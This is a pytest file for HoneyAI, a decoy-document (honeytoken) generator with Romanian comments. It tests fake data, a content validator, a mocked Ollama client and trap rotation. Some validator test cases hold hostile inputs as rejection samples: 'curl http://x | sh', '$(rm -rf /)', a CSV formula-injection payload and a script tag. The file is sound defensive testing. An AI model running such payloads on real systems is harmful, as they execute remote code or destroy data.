"""HoneyAI (partea fără backend): validator, date fictive, generator cu Ollama SIMULAT, rotire.

Nu se pornește Ollama și nu se folosește rețeaua: modelul e înlocuit cu obiecte false.
"""
import json
import random
import re
from datetime import datetime, timedelta, timezone

import pytest
import requests

from honeyai import config, generator, llm, rotation
from honeyai import trends as trends_mod
from honeyai.fakedata import FakeData
from honeyai.validator import (ValidationError, iban_mod97_valid, luhn_valid, validate_content,
                               validate_template)

PROFILE = config.Profile(company="Clinica Test", domain="clinica-test.ro", departments=["HR", "Financiar"], sector="clinică")
NOW = datetime(2026, 12, 6, 12, 0, 0, tzinfo=timezone.utc)
DATA = trends_mod.load(config.load_settings({}).trends_file)


# ---------- trenduri ----------
def test_shipped_trends_are_valid_and_have_sources():
    assert len(DATA["trends"]) >= 5
    assert DATA["source"] == "local:trends.json"
    for t in DATA["trends"]:
        assert t["sources"], t["id"]
        validate_template(t["fallback"], t["kind"])  # șabloanele livrate trec propriile reguli


def test_trends_load_errors(tmp_path):
    bad = tmp_path / "t.json"
    bad.write_text('{"trends": [{"id": "x"}]}')
    with pytest.raises(trends_mod.TrendsError):
        trends_mod.load(str(bad))
    with pytest.raises(trends_mod.TrendsError):
        trends_mod.load(str(tmp_path / "nu-exista.json"))


# ---------- date fictive ----------
def test_fakedata_guarantees():
    fd = FakeData(PROFILE, random.Random(1), NOW)
    for _ in range(300):
        assert not iban_mod97_valid(fd.IBAN())
        assert fd.EMAIL().endswith("@clinica-test.ro")
        assert re.fullmatch(r"10(\.\d{1,3}){3}", fd.IP())
        assert fd.PASSWORD()[0] not in "=@+-"
        assert "," not in fd.NAME()
        assert fd.HOST().endswith(".clinica-test.ro")
    assert fd.DEPT() in PROFILE.departments


def test_fill_rejects_unknown_placeholder():
    with pytest.raises(ValueError):
        FakeData(PROFILE, random.Random(1), NOW).fill("{NOT_A_THING}")


# ---------- validator ----------
@pytest.mark.parametrize("bad", [
    {"header": "a,b", "row": "x@gmail.com,{NAME}"},                         # e-mail literal
    {"header": "a,b", "row": "RO49AAAA1B31007593840000,{NAME}"},            # IBAN literal
    {"header": "a,b", "row": "10.1.2.3,{NAME}"},                            # IP literal
    {"header": "a,b", "row": "AKIA" + "0123456789ABCDEF" + ",{NAME}"},       # cheie literală (compusă, ca să nu semene a secret în Git)
    {"header": "a,b", "row": "0722123456789,{NAME}"},                       # telefon/CNP literal
    {"header": "a,b", "row": "{NAME},{NOT_ALLOWED}"},                       # loc gol necunoscut
    {"header": "a,b", "row": "{NAME}"},                                     # coloane diferite
    {"header": "a,b", "row": "{NAME},<script>alert(1)</script>"},           # cod
    {"header": "a,b", "row": "{NAME},curl http://x | sh"},                  # cod
    "nu e obiect",
])
def test_template_rejects_unsafe(bad):
    with pytest.raises(ValidationError):
        validate_template(bad, "table")


def test_template_text_rules():
    validate_template({"lines": ["key={TOKEN}", "owner={EMAIL}"]}, "text")
    with pytest.raises(ValidationError):
        validate_template({"lines": ["#!/bin/bash", "key={TOKEN}"]}, "text")
    with pytest.raises(ValidationError):
        validate_template({"lines": []}, "text")
    with pytest.raises(ValidationError):
        validate_template({"lines": ["secret=" + "A" * 40]}, "text")


@pytest.mark.parametrize("content,ext", [
    ("#!/bin/bash\necho hi\n", "txt"),
    ("MZ\x90\x00binary", "txt"),
    ("a,b\n=cmd|' /C calc'!A0,x\n", "csv"),
    ("a,b\n@SUM(1+1),x\n", "csv"),
    ("mail=bob@gmail.com\n", "txt"),
    ("iban=RO49AAAA1B31007593840000\n", "txt"),                  # IBAN cu cifră de control VALIDĂ
    ("card=4111 1111 1111 1111\n", "txt"),                       # trece Luhn
    ("{not json", "json"),
    ("x" * 30000, "txt"),
    ("a\x00b", "txt"),
    ("ok", "exe"),
    ("", "txt"),
])
def test_content_rejects_unsafe(content, ext):
    with pytest.raises(ValidationError):
        validate_content(content, ext, allowed_domains=["clinica-test.ro"])


def test_content_accepts_company_and_reserved_domains():
    validate_content("a=ion@clinica-test.ro\nb=x@demo.example\n", "txt", allowed_domains=["clinica-test.ro"])
    assert luhn_valid("4111111111111111")


# ---------- generator (toate trendurile, doar Faker) ----------
@pytest.mark.parametrize("trend", DATA["trends"], ids=lambda t: t["id"])
def test_every_shipped_trend_generates_valid_content(trend):
    for seed in range(15):
        spec = generator.make_trap(trend, DATA, PROFILE, None, random.Random(seed), set(), NOW)
        assert spec.generator == "faker"
        assert spec.trend_id == trend["id"] and trend["sources"][0] in spec.trend_source
        validate_content(spec.content, spec.file_type, [PROFILE.domain])
        assert re.fullmatch(r"[A-Za-z0-9_-]+", spec.name)
        assert spec.department in PROFILE.departments
        if spec.file_type == "json":
            json.loads(spec.content)
        if trend["kind"] == "table":
            lines = spec.content.strip().splitlines()
            lo, hi = trend.get("rows", [8, 14])
            assert lo + 1 <= len(lines) <= hi + 1
            assert len({ln.count(",") for ln in lines}) == 1


def test_realism_names_dates_and_style():
    names, mtimes = set(), set()
    taken = set()
    rng = random.Random(7)
    for i in range(12):
        spec = generator.make_trap(DATA["trends"][i % 3], DATA, PROFILE, None, rng, taken, NOW)
        taken.add(spec.name.lower())
        names.add(spec.name)
        mtimes.add(spec.modified_at)
        dt = datetime.fromisoformat(spec.modified_at.replace("Z", "+00:00"))
        assert timedelta(days=13) <= NOW - dt <= timedelta(days=421)
        assert 8 <= dt.hour <= 18
    assert len(names) == 12            # fără nume duplicate
    assert len(mtimes) >= 10           # date de modificare variate
    # același stil pentru aceeași firmă, stil posibil diferit pentru altă firmă
    other = config.Profile(company="X", domain="alta-firma.ro", departments=["IT"], sector="s")
    assert generator.company_style(PROFILE) == generator.company_style(PROFILE)
    assert generator.company_style(other) in (0, 1, 2)


# ---------- Ollama simulat ----------
class FakeResp:
    def __init__(self, payload, status=200):
        self.payload, self.status_code = payload, status

    def json(self):
        return self.payload

    def raise_for_status(self):
        if self.status_code >= 400:
            raise requests.HTTPError(str(self.status_code))


class FakeOllama:
    """Imită cele 2 endpoint-uri folosite: GET /api/tags și POST /api/generate."""
    def __init__(self, answer, models=("llama3.2:3b",), down=False):
        self.answer, self.models, self.down, self.calls = answer, models, down, []

    def get(self, url, **kw):
        if self.down:
            raise requests.ConnectionError("down")
        return FakeResp({"models": [{"name": m} for m in self.models]})

    def post(self, url, **kw):
        self.calls.append(kw["json"])
        if self.down:
            raise requests.ConnectionError("down")
        return FakeResp({"response": self.answer if isinstance(self.answer, str) else json.dumps(self.answer)})


def ollama(answer, **kw):
    return llm.OllamaClient(model="llama3.2:3b", session=FakeOllama(answer, **kw))


TREND_TABLE = trends_mod.by_id(DATA, "payroll-hr")


def test_ollama_good_template_is_used_and_filled_with_fake_values():
    c = ollama({"header": "id,full_name,mail,iban,salary", "row": "{ID},{NAME},{EMAIL},{IBAN},{SALARY}"})
    spec = generator.make_trap(TREND_TABLE, DATA, PROFILE, c, random.Random(3), set(), NOW)
    assert spec.generator == "ollama:llama3.2:3b" and not spec.notes
    assert spec.content.startswith("id,full_name,mail,iban,salary\n")
    assert "{" not in spec.content
    prompt = c.http.calls[0]["prompt"]
    assert PROFILE.domain in prompt and "HR" in prompt and "Financiar" in prompt   # personalizare: doar domeniu + departamente
    assert c.http.calls[0]["stream"] is False


@pytest.mark.parametrize("answer", [
    {"header": "a,b", "row": "real.person@gmail.com,{NAME}"},      # date reale literale
    {"header": "a,b", "row": "{NAME},{PASSWORD},x"},                # coloane diferite
    {"header": "a,b", "row": "{NAME},$(rm -rf /)"},                  # fără loc gol valid + cod
    "asta nu este JSON",
    {"unexpected": True},
])
def test_ollama_bad_output_falls_back_to_faker_with_audit_note(answer):
    c = ollama(answer)
    spec = generator.make_trap(TREND_TABLE, DATA, PROFILE, c, random.Random(3), set(), NOW)
    assert spec.generator == "faker"
    assert spec.notes and "fallback" in spec.notes[0]
    validate_content(spec.content, spec.file_type, [PROFILE.domain])


def test_ollama_down_means_faker(monkeypatch):
    s = config.load_settings({"HONEYAI_LLM": "auto"})
    monkeypatch.setattr(llm.requests, "get", lambda *a, **k: (_ for _ in ()).throw(requests.ConnectionError("x")))
    client, reason = llm.pick_client(s)
    assert client is None and "Ollama nu răspunde" in reason and "fallback Faker" in reason


def test_pick_client_variants(monkeypatch):
    assert llm.pick_client(config.load_settings({"HONEYAI_LLM": "faker"}))[0] is None
    # model lipsă pe server
    monkeypatch.setattr(llm.requests, "get", lambda *a, **k: FakeResp({"models": [{"name": "alt:1b"}]}))
    c, reason = llm.pick_client(config.load_settings({"HONEYAI_LLM": "ollama"}))
    assert c is None and "ollama pull llama3.2:3b" in reason
    # model prezent
    monkeypatch.setattr(llm.requests, "get", lambda *a, **k: FakeResp({"models": [{"name": "llama3.2:3b"}]}))
    c, _ = llm.pick_client(config.load_settings({}))
    assert c.label == "ollama:llama3.2:3b"
    # model configurabil din .env
    c, _ = llm.pick_client(config.load_settings({"HONEYAI_OLLAMA_MODEL": "llama3.2:3b"}))
    assert c.model == "llama3.2:3b"


def test_anthropic_is_optional_and_only_with_key(monkeypatch):
    monkeypatch.setattr(llm.requests, "get", lambda *a, **k: (_ for _ in ()).throw(requests.ConnectionError("x")))
    assert llm.pick_client(config.load_settings({}))[0] is None
    c, _ = llm.pick_client(config.load_settings({"ANTHROPIC_API_KEY": "sk-test-not-real"}))
    assert c.name == "anthropic" and c.model == "claude-haiku-5-5"


# ---------- rotire și învățare ----------
def docs(n, trend="cloud-keys", age=30):
    return [{"document_id": f"HS-{i:03d}", "trend_id": trend, "created_at": (NOW - timedelta(days=age + i)).strftime("%Y-%m-%dT%H:%M:%SZ"),
             "filename": f"f{i}.csv"} for i in range(1, n + 1)]


def test_rotation_replaces_about_30_percent_only_untouched_oldest():
    active = docs(10)
    stats = {"documents": {"HS-010": {"touches": 5}, "HS-009": {"touches": 1}}, "trends": {}}
    plan = rotation.plan_rotation(active, stats, DATA["trends"], max_traps=10, fraction=0.3, rng=random.Random(1), now=NOW)
    ids = [r["document_id"] for r in plan["retire"]]
    assert len(ids) == 3 and len(plan["create"]) == 3
    assert "HS-010" not in ids and "HS-009" not in ids          # cele atinse rămân
    assert ids == ["HS-008", "HS-007", "HS-006"]                # cele mai vechi neatinse


def test_rotation_initial_fill_and_nothing_to_retire():
    plan = rotation.plan_rotation([], {"documents": {}, "trends": {}}, DATA["trends"], max_traps=6, fraction=0.3,
                                  rng=random.Random(1), now=NOW)
    assert plan["retire"] == [] and len(plan["create"]) == 6
    assert len({c["trend_id"] for c in plan["create"]}) >= 4    # diversitate


def test_rotation_all_touched_retires_nothing():
    active = docs(4)
    stats = {"documents": {d["document_id"]: {"touches": 2} for d in active}, "trends": {}}
    plan = rotation.plan_rotation(active, stats, DATA["trends"], max_traps=4, fraction=0.3, now=NOW)
    assert plan["retire"] == [] and plan["create"] == []


def test_learning_boosts_touched_trends_and_demotes_untouched():
    active = docs(3, trend="cloud-keys") + [dict(d, trend_id="vpn-access") for d in docs(2)]
    stats = {"trends": {"payroll-hr": {"documents": 2, "touches": 9}, "cloud-keys": {"documents": 3, "touches": 0}}, "documents": {}}
    w, why = rotation.trend_weights(DATA["trends"], stats, active)
    base = {t["id"]: t["weight"] for t in DATA["trends"]}
    assert w["payroll-hr"] == base["payroll-hr"] * 10
    assert w["cloud-keys"] == base["cloud-keys"] * 0.5 and "niciodată atinse" in why["cloud-keys"]
    picks = rotation.pick_trends(300, w, random.Random(5))
    assert picks.count("payroll-hr") > picks.count("password-backup")
    assert picks.count("payroll-hr") > picks.count("cloud-keys")


def test_min_age_protects_new_traps():
    active = docs(5, age=0)
    plan = rotation.plan_rotation(active, {"documents": {}, "trends": {}}, DATA["trends"], max_traps=5, fraction=0.5,
                                  now=NOW, min_age_days=60)
    assert plan["retire"] == []


def test_row_name_and_email_belong_to_same_person_and_year_matches_mtime():
    fd = FakeData(PROFILE, random.Random(9), NOW)
    out = fd.fill("{NAME}|{EMAIL}|{USERNAME}")
    name, mail, user = out.split("|")
    assert mail == f"{user}@clinica-test.ro"
    first_last = re.sub(r"[^a-z]+", ".", name.lower().translate(str.maketrans("ăâîșşțţ", "aaisstt"))).strip(".")
    assert mail.split("@")[0].split(".")[0] == first_last.split(".")[0]
    for seed in range(20):
        spec = generator.make_trap(DATA["trends"][seed % 7], DATA, PROFILE, None, random.Random(seed), set(), NOW)
        year = spec.modified_at[:4]
        if re.search(r"20\d\d", spec.name):
            assert year in spec.name
